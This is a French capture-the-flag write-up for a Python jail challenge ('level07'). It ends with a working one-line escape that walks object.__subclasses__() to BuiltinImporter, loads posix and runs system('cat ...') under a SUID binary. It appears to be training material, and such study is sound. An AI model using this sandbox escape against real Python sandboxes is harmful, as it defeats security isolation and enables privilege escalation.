# level07 — jail (pyjail)

## Cible
Au login, level07 tombe dans un faux shell (« Validator ») : le binaire SUID
`snowcrash` (appartenant à flag07, dans `/opt/snowcrash/level07/`) lance un jail
Python (`jail.py`). Le jail évalue l'input comme du Python, mais avec
`__builtins__` VIDÉ — aucun outil direct (`open`, `import`, `__import__`, `eval`,
`dir`, `help`… tous retirés). Comme le jail tourne sous le binaire SUID, le code
exécuté tourne en tant que flag05... non : en tant que flag07.

## Vulnérabilité
Vider `__builtins__` retire les NOMS, pas les OBJETS. En Python tout est un
objet, et chaque objet mène, via sa classe, à la racine `object`. On remonte
donc le graphe des classes (`object.__subclasses__()`), on y retrouve un
importeur (`BuiltinImporter`) qui permet de charger un module système malgré
l'absence de `__import__`, et on exécute une commande. Le binaire étant SUID,
la commande s'exécute en flag07.

## Découverte
    ls -l /opt/snowcrash/level07/     # snowcrash SUID flag07 ; jail.py lisible (groupe level07)
    print(1+1)                        # -> 2  : c'est bien un eval Python
    print(__builtins__)               # -> {} : builtins vidé (open/import/dir/... absents)
    print([].__class__)               # l'introspection passe
    print(object.__subclasses__())    # liste des classes chargées -> on y repère BuiltinImporter

## Exploitation
Depuis le faux shell (eval Python), en UNE seule expression (pas d'affectation
possible, builtins vide -> on passe par le graphe d'objets) :

    [c for c in object.__subclasses__() if c.__name__ == 'BuiltinImporter'][0].load_module('posix').system('cat /home/flag07/.flag')

    # chaîne :
    #   object.__subclasses__()                 -> toutes les classes chargées
    #   [...][0]                                 -> handle sur BuiltinImporter (par filtre sur __name__)
    #   .load_module('posix')                    -> module système built-in (backend Unix d'os)
    #   .system('cat /home/flag07/.flag')        -> exécuté en flag07 (SUID)
